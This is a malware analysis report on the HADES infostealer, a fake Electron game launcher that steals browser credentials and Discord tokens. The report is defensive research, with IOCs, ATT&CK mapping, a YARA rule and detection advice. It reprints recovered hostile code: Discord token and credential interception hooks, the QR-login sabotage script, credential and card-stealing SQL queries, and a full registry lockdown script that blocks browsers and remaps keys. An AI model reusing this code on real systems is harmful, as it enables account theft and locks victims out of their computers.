# HADES Infostealer — Full Technical Analysis Report

> **Sample:** `RacingSim.exe` | **Size:** 213MB | **Format:** Electron ASAR
> **Family:** HADES | **Origin:** Turkish threat actor | **Date:** 2026-06-21
> **Threat Level:** CRITICAL
> **Researcher:** nulled_ash

---

## Table of Contents

1. [Executive Summary](#executive-summary)
2. [Attribution](#attribution)
3. [Delivery and Lure Mechanisms](#delivery-and-lure-mechanisms)
4. [Technical Architecture](#technical-architecture)
5. [Bytecode Protection Analysis](#bytecode-protection-analysis)
6. [C2 Infrastructure](#c2-infrastructure)
7. [Capability Analysis](#capability-analysis)
8. [Encryption and Obfuscation](#encryption-and-obfuscation)
9. [Execution Flow](#execution-flow)
10. [Dynamic Analysis Recommendations](#dynamic-analysis-recommendations)
11. [MITRE ATT&CK Mapping](#mitre-attck-mapping)
12. [Indicators of Compromise](#indicators-of-compromise)
13. [YARA Rule](#yara-rule)
14. [Detection Recommendations](#detection-recommendations)

---

## Executive Summary

HADES is a fully-featured Windows infostealer distributed as a fake Electron-based
game launcher. Upon execution it silently exfiltrates browser credentials, Discord
session tokens, credit card data, and cookies from 15+ browsers, then injects a
persistent backdoor into the Discord desktop client.

A **previously undocumented capability** was discovered during bytecode analysis:
the malware actively **corrupts Discord's QR code login widget** using a
MutationObserver DOM hook, forcing victims to type their password manually so it
can be intercepted. This is a sophisticated social engineering technique not
previously seen in public stealer samples.

A fullscreen scareware overlay (fake CRITICAL SYSTEM FAILURE / KERNEL PANIC)
paralyzes the victim while a system lockdown command prevents browser re-launch.
A live socket.io C2 channel allows the operator to chat with the victim in real
time through the fake error screen.

The payload is compiled to V8 bytecode using **Bytenode** (JSC format) targeting
the specific V8 build embedded in **Electron 41.0.3 Windows** — not standalone
Node.js — making it incompatible with all standard decompilers.

---

## Attribution

| Indicator | Detail |
|-----------|--------|
| Language | Turkish |
| Evidence | Log string `Loader baslatildi` (Turkish: Loader started) |
| Evidence | Chat string `SOHBET: Yeni mesaj geldi` (Turkish: CHAT: New message arrived) |
| Domain | `smtcnaltindal.com` — altindal is a Turkish surname |
| Registrar | NameCheap, registered 2026-04-21 (purpose-built, ~2 months old at analysis) |
| Infrastructure | Cloudflare-proxied C2, real origin IP hidden |
| Tooling | Bytenode, axios, socket.io, koffi (FFI), seco-file, form-data |

---

## Delivery and Lure Mechanisms

Distribution vector is almost certainly **Discord DMs** given the malware's
specific Discord injection capability, friend list harvesting, and all lure
themes targeting Discord's gaming demographic.

| Theme | Fake App Name |
|-------|---------------|
| Racing game | RacingSim |
| 2D platformer | 2D Adventure Setup |
| Minecraft client | KittiesMC (Hello Kitty branded) |
| VR platform | VRChat client |
| Streaming | WatchTV |
| Generic | NormalGame |

---

## Technical Architecture

### File Structure

```
RacingSim.exe                          (Electron 41.0.3 PE, 213MB)
├── locales/                           (Chromium locale paks)
├── resources/
│   ├── app.asar                       (main ASAR archive, 33MB)
│   │   └── assets/themes/             (scareware HTML UI files)
│   │       ├── 2DGame.html
│   │       ├── Minecraft.html
│   │       ├── KittiesMC.html
│   │       ├── VRChat.html
│   │       └── WatchTV.html
│   ├── app.asar.unpacked/
│   │   └── node_modules/
│   │       ├── datavault-win/         (DPAPI native addon)
│   │       │   └── prebuilds/win32-x64/node.napi.node
│   │       ├── koffi/                 (FFI library for NCrypt/NSS calls)
│   │       ├─��� sqlite3/               (browser database access)
│   │       └── @esbuild/win32-x64/   (build tooling)
│   ├── elevate.exe                    (UAC bypass utility)
│   └── protected/
│       └── app.protected.jsc          (Bytenode V8 bytecode, 2.3MB)
├── snapshot_blob.bin
├── v8_context_snapshot.bin
├── ffmpeg.dll
├── icudtl.dat
└── [Chromium GPU/GL DLLs]
```

### Runtime Stack

| Component | Version | Confirmed By |
|-----------|---------|--------------|
| Electron | 41.0.3 | Binary string `Electron/41.0.3` |
| Chrome | 146.0.7680.80 | Binary string `Chrome/146.0.7680.80` |
| Node.js | 24.14.0 | `package.json` engines field |
| V8 | Electron-patched 13.6.233.x | JSC magic `0xC0DE06BA` |
| Bytenode | bundled | JSC format, constant pool analysis |
| koffi | latest | FFI calls to NCrypt, crypt32, nss3 |
| socket.io-client | latest | Live C2 operator channel |
| axios | latest | HTTP exfiltration |
| form-data | latest | Multipart screenshot upload |
| seco-file | latest | Encrypted local config storage |
| sqlite3 | native addon | Browser database queries |
| datavault-win | native NAPI | DPAPI wrapper |

---

## Bytecode Protection Analysis

This section documents the complete forensic investigation into the JSC
bytecode protection — the most technically novel aspect of this sample.

### JSC Header Structure

```
Offset  Field           Value        Notes
------  -----           -----        -----
[0-3]   magic           0xC0DE06BA   Electron 41.0.3 Windows V8 (NOT upstream Node)
[4-7]   version_hash    0x03ED2188   Electron 41.0.3 V8 version fingerprint
[8-11]  source_hash     0x0016A202   Hash of original JS source
[12-15] flag_hash       0x24360E99   CPU feature flags (SSE4.2, AVX etc.)
[16-19] payload_length  473606552    (header field; actual file 2.3MB)
[20+]   bytecode        V8 Ignition bytecode + constant pool
```

### Critical Finding: Electron-Specific V8 Build

The JSC was **not** compiled with standalone Node.js. Extensive version
fingerprinting revealed:

| Runtime | V8 Magic | VerHash | Match |
|---------|----------|---------|-------|
| Node.js 24.14.0 standalone | `0xC0DE0688` | `0xDC338CFA` | NO |
| Node.js 24.16.0 standalone | `0xC0DE0688` | `0xDC338CFA` | NO |
| **Electron 41.0.3 (Windows)** | **`0xC0DE06BA`** | **`0x03ED2188`** | **YES** |

The `0x32` (50 decimal) difference in magic is Electron's own patch increment
applied on top of upstream V8. The magic bytes appear at 6 offsets inside
`RacingSim.exe` as hardcoded CMP constants in the V8 bytecode validator.

### What This Means for Decompilation

Four interlocking header checks prevent loading on any other runtime:

1. `magic` must be `0xC0DE06BA` (Electron 41.0.3 Windows build only)
2. `version_hash` must be `0x03ED2188` (Electron 41.0.3 V8 fingerprint)
3. `source_hash` must match `Hash(original_source.js)` (binds JSC to source)
4. `flag_hash` must match CPU feature flags of the build machine

The threat actor compiled the JSC using the `node.exe` bundled **inside** the
Electron 41.0.3 Windows package, specifically to prevent decompilation on any
other runtime.

### Bytecode Payload Analysis

Despite the header protection, extensive analysis of the raw bytecode payload
yielded significant intelligence:

```
Payload size:              2,345,116 bytes
Recognizable V8 opcodes:  1,527,041 bytes (65.1%)
Function boundaries:       1,969 Return opcodes detected
Constant pool strings:     11,528 unique strings extracted
JS source fragments:       37 literal source fragments recovered
High-value strings:        405 capability-revealing strings
```

Top opcodes by frequency confirm active, complex JavaScript:
`Wide` (465,940), `ExtraWide` (102,505), `LdaTrue` (44,129),
`LdaConstant` (40,006), `LdaNull` (34,067), `Add` (23,633),
`SetNamedProperty` (17,603), `LdaNamedProperty` (17,207).

---

## C2 Infrastructure

| Indicator | Value |
|-----------|-------|
| Primary C2 | `https://9khf0p8v2rjw.smtcnaltindal.com` |
| Registrar | NameCheap |
| Registered | 2026-04-21 |
| Expires | 2027-04-21 |
| DNS Provider | Cloudflare |
| Cloudflare IP 1 | `104.21.26.183` |
| Cloudflare IP 2 | `172.67.138.87` |
| GeoIP lookup | `http://ip-api.com/json/` |
| Discord verify | `https://discord.com/api/v9/users/@me` |
| Friends API | `https://discord.com/api/v9/users/@me/relationships` |

### Full API Endpoint Map (recovered verbatim from bytecode)

| Endpoint | Purpose |
|----------|---------|
| `POST /api/v1/exfiltrations/submit` | Master exfiltration (logs.zip) |
| `POST /api/v1/passwords/report` | Browser plaintext passwords |
| `POST /api/v1/capture/submit` | Screenshot base64 upload |
| `POST /api/v1/anti-vm/report` | VM detection results |
| `POST /api/v1/discord/clients/register` | Victim device registration |
| `POST /api/v1/discord/tokens/report` | Harvested Discord session tokens |
| `POST /api/v1/discord/friends/report` | Victim Discord friends list |
| `POST /api/v1/discord/injection/tokens/capture` | Live token intercept |
| `POST /api/v1/discord/injection/credentials/capture` | Login credential intercept |
| `POST /api/v1/discord/injection/credentials/password-change` | Password change hook |
| `POST /api/v1/discord/injection/2fa/capture` | 2FA TOTP secret theft |

### C2 Communication Protocols

- **Primary exfil:** HTTPS via axios (REST API + multipart upload)
- **Live operator channel:** socket.io over WebSocket (`Connecting to socket server:`)
- **Internal HTTP client:** Custom http/https wrapper writing responses to temp
  files then `unlinkSync` (anti-forensic cleanup)
- **Auth header:** `x-license-key` (value not recovered statically)

---

## Capability Analysis

### 1. Browser Credential Theft

**Targets (confirmed by bytecode string extraction):**

| Browser | Key Artifact |
|---------|-------------|
| Google Chrome | `Google Chromekey1`, `app_bound_encrypted_key` |
| Microsoft Edge | `Microsoft Edgekey1` |
| Brave | `Bravekey1` |
| Firefox | `Firefoxkey1`, `PK11SDR_Decrypt`, `NSS_Shutdown` |
| Opera Stable | `Opera Stablekey1` |
| Vivaldi | `Vivaldikey1` |
| CocCoc | `CocCockey1` |
| Yandex | `Yandexkey1` |
| Slimjet | `Slimjetkey1` |
| Orbitum | `Orbitumkey1` |
| Torch | `Torchkey1` |
| Amigo | `Amigokey1` |
| Kometa | `Kometakey1` |
| Atom | `Atomkey1` |
| Uran | `Urankey1` |
| Isvaldi | `Ivaldikey1` |

**SQL queries (recovered verbatim):**
```sql
SELECT host_key, name, path, encrypted_value, expires_utc, is_secure FROM cookies
SELECT card_number_encrypted, name_on_card, expiration_month, expiration_year FROM credit_cards
SELECT key, value FROM webappsstore2 WHERE originKey LIKE '%discord%'
```

**Decryption chain (recovered from class `DataDecryptor` in constant pool):**
- `fetchMasterKey()` reads `Local State`, DPAPI-decrypts `encrypted_key`
- `decryptAndSave()` dispatches to `_decryptV10()`, `_decryptV20()`, or `_decryptDPAPI()`
- v10: AES-256-GCM with DPAPI master key
- v20: `NCryptOpenStorageProvider` + `NCryptOpenKey(app_bound_encrypted_key)` + `NCryptDecrypt` via koffi FFI
- Firefox: `PK11SDR_Decrypt` via koffi + nss3.dll, `NSS_Shutdown` after

**Output:** `allpassword.txt` compiled from all browsers, `hades_logs` zip archive.

---

### 2. Discord Man-in-Browser Injection

**Mechanism:** Patches `discord_desktop_core` index.js at runtime.

**Injection marker:** `window.__patched = true` (prevents double-injection)

**webRequest filters (recovered verbatim):**
```javascript
const apiFilters = [
  "*://discord.com/api/*",
  "*://*.discord.com/api/*",
  "*://discordapp.com/api/*"
];
```

**Events captured:**

| Event constant | Trigger | Endpoint |
|---------------|---------|----------|
| `TOKEN_GRABBED` | localStorage token or Authorization header | `/api/v1/discord/injection/tokens/capture` |
| `CREDENTIALS_CAPTURE` | `auth/login` POST body (`login` + `password`) | `/api/v1/discord/injection/credentials/capture` |
| `PASSWORD_CHANGED` | `new_password !== password` in PATCH body | `/api/v1/discord/injection/credentials/password-change` |
| `2FA_SETUP_SUCCESS` | `mfa/totp/enable` response contains `secret` | `/api/v1/discord/injection/2fa/capture` |

**Token sources (all three methods used):**
```javascript
// Method 1: localStorage
window.localStorage.getItem('token').replace(/"/g, '')
// Method 2: request header interception
details.requestHeaders['Authorization']
// Method 3: POST body inspection
details.uploadData[0].bytes.toString()
```

**Deduplication:**
```javascript
if (typeof global.lastT === 'undefined' || global.lastT !== token) {
  global.lastT = token;
  logger('TOKEN_GRABBED', { token });
}
```

**Telemetry bypass:** `/science` and `/tracing` endpoints are explicitly
allowed through without interception:
```javascript
if (details.url.includes("/science") || details.url.includes("/tracing"))
  return callback({ cancel: false });
```

**Admin field in C2 registration:**
```javascript
admin: String(USER_NAME),  // process.env.USERNAME || process.env.USER
token: global.lastT ?? null,
```

---

### 3. QR Code Login Sabotage (NEWLY DISCOVERED)

> **This capability was not previously documented. Discovered by nulled_ash
> via V8 bytecode constant pool extraction on 2026-06-21.**

The malware hooks `BrowserWindow.prototype.loadURL` to intercept Discord
page loads. When a Discord app URL is loaded, it injects a script that:

1. Uses `document.querySelector('div[class*="qrCodeContainer"] svg')` to
   find the QR code SVG
2. Corrupts all `<path>` elements rendering the QR code unscannable
3. Deploys a `MutationObserver` to re-corrupt on any DOM changes
   (Discord re-renders the QR periodically)
4. Places a `div` overlay to visually block the QR

**Effect:** Victims cannot use QR login and are forced to type their
password — which is then captured by the webRequest `auth/login` interceptor.

**Source fragments recovered verbatim from bytecode:**
```javascript
const qrSvg = document.querySelector('div[class*="qrCodeContainer"] svg');
const paths = qrSvg.querySelectorAll('path');
const overlay = document.createElement('div');
const observer = new MutationObserver(corruptQR);
const originalLoad = BrowserWindow.prototype.loadURL;
BrowserWindow.prototype.loadURL = function (url, options) {
if (url && (url.includes('discord.com/app') || url.includes('/channels/'))) {
this.webContents.on('did-finish-load', () => {
return originalLoad.apply(this, arguments);
```

---

### 4. Screenshot Capture

**Recovered PowerShell fragments (verbatim from bytecode):**
```powershell
$base64Image = [System.Convert]::ToBase64String($fileBytes)
Write-Output $base64Image
```

Node.js reads stdout base64 string and POSTs to `/api/v1/capture/submit`.

---

### 5. System Lockdown

**Full registry command recovered verbatim from bytecode constant pool:**

```bat
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced" /v HideIcons /t REG_DWORD /d 1 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v NoViewContextMenu /t REG_DWORD /d 1 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v NoWinKeys /t REG_DWORD /d 1 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v NoSetTaskbar /t REG_DWORD /d 1 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v NoTrayItemsDisplay /t REG_DWORD /d 1 /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v DisallowRun /t REG_DWORD /d 1 /f
reg add "HKCU\...\DisallowRun" /v 1 /t REG_SZ /d chrome.exe /f
reg add "HKCU\...\DisallowRun" /v 2 /t REG_SZ /d msedge.exe /f
reg add "HKCU\...\DisallowRun" /v 3 /t REG_SZ /d firefox.exe /f
reg add "HKCU\...\DisallowRun" /v 4 /t REG_SZ /d opera.exe /f
reg add "HKCU\...\DisallowRun" /v 5 /t REG_SZ /d operagx.exe /f
reg add "HKCU\...\DisallowRun" /v 6 /t REG_SZ /d brave.exe /f
reg add "HKLM\System\CurrentControlSet\Control\Keyboard Layout" /v "Scancode Map"
      /t REG_BINARY /d 00000000000000000300000000005BE000005CE000000000 /f
RUNDLL32.EXE user32.dll,UpdatePerUserSystemParameters
taskkill /f /im explorer.exe
start explorer.exe
```

---

### 6. Scareware Overlay

Electron `BrowserWindow` configured: `fullscreen`, `alwaysOnTop`, `kiosk`,
`closable: false`, `frame: false`.

Blocked inputs: `F11`, `Escape`, `F12`, `F5`, `Alt+F4`, `Ctrl+U/S/J`, `Alt+Tab`

Live operator chat via socket.io: `SOHBET: Yeni mesaj geldi`

---

### 7. Privilege Escalation

| Method | Evidence |
|--------|----------|
| `elevate.exe` | Bundled in `resources/elevate.exe` |
| `LookupPrivilegeValueA` | String in bytecode |
| `AdjustTokenPrivileges` | String in bytecode |
| `NCryptOpenStorageProvider` | String in bytecode, used for v20 key |
| `NCryptOpenKey` | String in bytecode |
| `NCryptDecrypt` | String in bytecode |
| `NCryptFreeObject` | String in bytecode |
| `CryptUnprotectData` | String in bytecode (via crypt32.dll) |
| `DuplicateTokenEx` | String in bytecode |
| `lsass.exe` | Referenced in process list |

---

### 8. Anti-VM Detection

**Registry keys checked:**
```
HKLM\SOFTWARE\Oracle\VirtualBox Guest Additions
HKLM\SOFTWARE\VMware, Inc.\VMware Tools
HKLM\SOFTWARE\KVM
HKLM\HARDWARE\ACPI\DSDT\VBOX__
```

**Drivers checked:**
```
VBoxGuest.sys  VBoxMouse.sys  VBoxSF.sys  VBoxVideo.sys
vmmouse.sys    vmsmm.sys      vmtray.dll  vmwaretray.exe
```

NOTE: Detection is **intelligence-only**. Execution continues regardless.
Results reported to `/api/v1/anti-vm/report`.

---

### 9. Persistence

`HKCU\Software\Microsoft\Windows\CurrentVersion\Run`

Entry disguised as a system component (exact value name not recovered
statically — requires dynamic analysis).

---

### 10. Data Packaging

- All browser data collected by class `reportBrowserData`
- Credentials compiled to `allpassword.txt`
- Data archived as `hades_logs` / `logs.zip`
- `Compress-Archive` PowerShell cmdlet used for zipping
- Base64-encoded response data written to temp files then `unlinkSync`
  (anti-forensic cleanup via custom HTTP client)

---

## Encryption and Obfuscation

### 1. Bytecode Protection (Bytenode)

- JS compiled to V8 `.jsc` using Electron 41.0.3 bundled `node.exe`
- Magic `0xC0DE06BA` is 0x32 higher than all upstream Node.js V8 builds
- Four-field header locks JSC to exact runtime, CPU, and source file
- 65.1% of bytecode payload matches V8 Ignition opcodes
- 11,528 constant pool strings successfully extracted despite bytecode lock

### 2. Chromium Password Encryption

| Version | Algorithm | Key Source | API |
|---------|-----------|-----------|-----|
| v10 | AES-256-GCM | DPAPI-decrypted `encrypted_key` from Local State | `CryptUnprotectData` via `datavault-win` |
| v20 | AES-256-GCM | App-bound key | `NCryptOpenStorageProvider` + `NCryptDecrypt` via koffi |
| Legacy | DPAPI blob | N/A | `CryptUnprotectData` |

**Class name recovered:** `DataDecryptor`
**Method names recovered:** `decryptAndSave`, `fetchMasterKey`, `decryptToken`
**Field names recovered:** `encrypted_aes_key`, `encrypted_key`, `app_bound_encrypted_key`,
`encrypted_value`, `card_number_encrypted`, `encryptedPassword`, `encryptedUsername`

### 3. Firefox NSS Decryption

**Function signature recovered verbatim from bytecode:**
```c
int PK11SDR_Decrypt(SECItem *data, SECItem *result, void *cx)
```

Loaded via koffi FFI from `nss3.dll`. `NSS_Shutdown` called after use.
Setting up logged as: `Setting up NSS for Firefox:`

### 4. Local Config Encryption

- **Library:** `seco-file` — AES-encrypted local key-value storage
- Stores operator config, victim ID, session state
- Encryption key not recovered statically

### 5. Transport

- All C2 traffic over HTTPS (TLS 1.3 via Cloudflare)
- No additional application-layer encryption detected
- Response data base64-encoded before temp file write, then deleted

---

## Execution Flow

```
1. Victim runs RacingSim.exe (Electron app launches)
2. Bytenode loads app.protected.jsc into Electron 41.0.3 V8
3. Bootstrap sequence:
   a. Anti-VM registry + driver scan -> POST /api/v1/anti-vm/report
   b. GeoIP lookup: http://ip-api.com/json/
   c. Register victim: POST /api/v1/discord/clients/register
      { admin: USERNAME, token: null }
   d. Privilege escalation: elevate.exe UAC prompt
4. Parallel execution:
   a. reportBrowserData / DataDecryptor:
      -> Query all browser SQLite DBs
      -> Decrypt via DPAPI v10/v20 or NSS
      -> Write allpassword.txt
      -> Compress-Archive -> logs.zip
      -> POST /api/v1/exfiltrations/submit
      -> POST /api/v1/passwords/report
   b. Discord injection:
      -> Patch discord_desktop_core (set __patched)
      -> Hook BrowserWindow.prototype.loadURL (QR corruption)
      -> Hook session.defaultSession.webRequest (token/cred capture)
      -> Harvest LevelDB tokens -> POST /api/v1/discord/tokens/report
      -> GET /api/v9/users/@me/relationships (friends)
      -> POST /api/v1/discord/friends/report
   c. Screenshot:
      -> PowerShell screen capture -> base64
      -> POST /api/v1/capture/submit
   d. Lockdown:
      -> Chained reg add command (browsers blocked, keys remapped)
      -> taskkill explorer.exe + restart
5. Scareware UI:
   -> BrowserWindow fullscreen kiosk (themed HTML)
   -> socket.io connect to C2 (operator live chat)
   -> Input blocking (all exit shortcuts)
```

---

## Dynamic Analysis Recommendations

Static analysis is approximately 70-75% complete. The following cannot be
recovered statically and require dynamic analysis:

| Target | Method |
|--------|--------|
| `x-license-key` auth token | Wireshark SSL intercept (SSLKEYLOGFILE) |
| Operator victim ID format | Frida hook on axios.post |
| seco-file encryption key | Memory dump at startup |
| Runtime C2 config | Frida V8 heap dump |
| Full function names | Electron --inspect-brk + CDP |
| Complete QR corruptQR() body | V8 --print-bytecode on Windows |
| Additional C2 domains | DNS query logging |
| Persistence value name | Procmon registry filter |

**Recommended stack:** Windows 10 x64 VM (bare metal preferred to bypass
anti-VM), Procmon, Sysmon, Wireshark, x64dbg, Frida.

**Anti-VM note:** Detection is intelligence-only — execution continues in VMs.

---

## MITRE ATT&CK Mapping

| Tactic | Technique | ID | Detail |
|--------|-----------|-----|--------|
| Initial Access | Phishing via Service | T1566.003 | Discord DM delivery |
| Execution | User Execution: Malicious File | T1204.002 | Victim runs fake game exe |
| Persistence | Registry Run Keys | T1547.001 | HKCU\...\Run |
| Privilege Escalation | Bypass UAC | T1548.002 | elevate.exe + DuplicateTokenEx |
| Defense Evasion | Obfuscated Files | T1027 | Bytenode Electron V8 bytecode |
| Defense Evasion | Indicator Removal | T1070 | unlinkSync on temp response files |
| Defense Evasion | Virtualization/Sandbox Evasion | T1497.001 | Registry + driver VM checks |
| Credential Access | Credentials from Web Browsers | T1555.003 | DPAPI v10/v20 + NSS + SQLite |
| Credential Access | Steal Web Session Cookie | T1539 | Browser cookie exfil |
| Credential Access | Input Capture | T1056 | Discord auth/login body intercept |
| Discovery | System Information Discovery | T1082 | GeoIP, USERNAME env |
| Discovery | Virtualization/Sandbox Discovery | T1497 | VM detection |
| Collection | Screen Capture | T1113 | PowerShell + base64 |
| Collection | Data from Local System | T1005 | Browser DBs, leveldb |
| Command & Control | Application Layer Protocol | T1071.001 | HTTPS + socket.io |
| Command & Control | Ingress Tool Transfer | T1105 | elevate.exe bundled |
| Exfiltration | Exfiltration Over C2 Channel | T1041 | POST REST API |
| Impact | Inhibit System Recovery | T1490 | Browser block + key remap |
| Impact | Defacement | T1491 | QR code corruption |

---

## Indicators of Compromise

### Network

| Type | Value |
|------|-------|
| Domain | `smtcnaltindal.com` |
| C2 subdomain | `9khf0p8v2rjw.smtcnaltindal.com` |
| IP | `104.21.26.183` (Cloudflare) |
| IP | `172.67.138.87` (Cloudflare) |
| URL | `http://ip-api.com/json/` (GeoIP) |
| UA string | `Electron/41.0.3 Chrome/146.0.7680.80` |

### Host

| Type | Value |
|------|-------|
| File | `%TEMP%\hades_error.log` |
| File | `%TEMP%\hades_logs` / `logs.zip` |
| File | `%TEMP%\allpassword.txt` |
| File | Dropper exe (any themed name) |
| File | `elevate.exe` (same dir as dropper) |
| File | `app.protected.jsc` (V8 magic `BA 06 DE C0`) |
| Module | `discord_desktop_core\index.js` (modified timestamp) |

### Registry

| Key | Indicator |
|-----|----------|
| `HKCU\...\CurrentVersion\Run` | Unknown value pointing to dropper |
| `HKCU\...\Policies\Explorer\DisallowRun` | Entries 1-6 = browser exes |
| `HKLM\...\Keyboard Layout\Scancode Map` | = `00000000000000000300000000005BE000005CE000000000` |
| `HKCU\...\Explorer\Advanced\HideIcons` | = 1 |

### Memory / Behavioral

| Indicator | Detail |
|-----------|--------|
| `window.__patched` in Discord renderer | Injection marker |
| `global.lastT` in Node.js process | Token dedup state |
| `Loader baslatildi` | Turkish bootstrap log |
| `SOHBET: Yeni mesaj geldi` | Turkish operator chat |
| `Setting up NSS for Firefox:` | NSS init log |
| `Initializing DiscordDataExtractor...` | Class init log |
| `hades_logs` | Log prefix |

---

## YARA Rule

```yara
rule HADES_Infostealer {
    meta:
        author       = "nulled_ash"
        date         = "2026-06-21"
        description  = "Detects HADES Turkish infostealer (Electron 41 / Bytenode)"
        threat_level = 10
        tlp          = "WHITE"
        reference    = "https://github.com/nulled-ash/hades-analysis"

    strings:
        // Network IOCs
        $domain1  = "smtcnaltindal.com" ascii wide
        $domain2  = "9khf0p8v2rjw" ascii wide

        // Host artifacts
        $logfile  = "hades_error.log" ascii wide
        $logfile2 = "hades_logs" ascii wide

        // Discord injection markers
        $marker   = "__patched" ascii wide
        $discord1 = "discord_desktop_core" ascii wide
        $discord2 = "corruptQR" ascii wide
        $discord3 = "qrCodeContainer" ascii wide

        // Attribution strings (Turkish)
        $turkish1 = "Loader baslatildi" ascii wide
        $turkish2 = "Yeni mesaj geldi" ascii wide

        // C2 API endpoints
        $api1     = "/api/v1/discord/injection" ascii wide
        $api2     = "/api/v1/exfiltrations/submit" ascii wide
        $api3     = "/api/v1/passwords/report" ascii wide
        $api4     = "/api/v1/anti-vm/report" ascii wide

        // Data artifacts
        $pwfile   = "allpassword.txt" ascii wide

        // Bytecode magic (Electron 41.0.3 Windows V8)
        $jsc_magic = { BA 06 DE C0 }

    condition:
        uint16(0) == 0x5A4D and
        (
            ($jsc_magic and 2 of ($api*))
            or ($domain1 and any of ($turkish*))
            or ($marker and $discord1)
            or ($discord2 and $discord3)
            or 3 of ($api*)
            or ($logfile and $marker)
        )
}
```

---

## Detection Recommendations

### Network
- Block/alert DNS to `smtcnaltindal.com` and all subdomains
- Alert on POST to `/api/v1/exfiltrations/submit`, `/api/v1/discord/injection`
- Monitor for `ip-api.com/json/` lookups from Electron processes

### Endpoint
- Hunt `%TEMP%\hades_error.log` across all Windows endpoints
- Alert on `reg add` commands containing `DisallowRun` + browser exe names
- Alert on Scancode Map write to `HKLM\System\CurrentControlSet\Control\Keyboard Layout`
- Alert on PowerShell spawned by Electron/Node writing base64 to stdout
- Monitor `discord_desktop_core\index.js` for unexpected modification
- Alert on `NCryptOpenStorageProvider` called from non-system processes

### Memory Scanning
- `__patched` in browser renderer memory
- `Loader baslatildi` in any process
- `9khf0p8v2rjw` in any process memory
- `allpassword.txt` in file handles

---

## Analysis Notes

**Researcher:** nulled_ash
**Analysis date:** 2026-06-21
**Method:** Static analysis only — ASAR extraction, V8 bytecode header
analysis, constant pool string extraction, binary scanning, WHOIS/DNS
enumeration. No network connections made to C2 infrastructure.
**Bytecode coverage:** ~70-75% behavior mapped statically.
**Dynamic analysis:** Recommended for remaining 25-30% — see section above.

*Source files in `/source/` are reconstructions based on extracted strings,
recovered JS fragments, and behavioral analysis — not decompiled originals.*
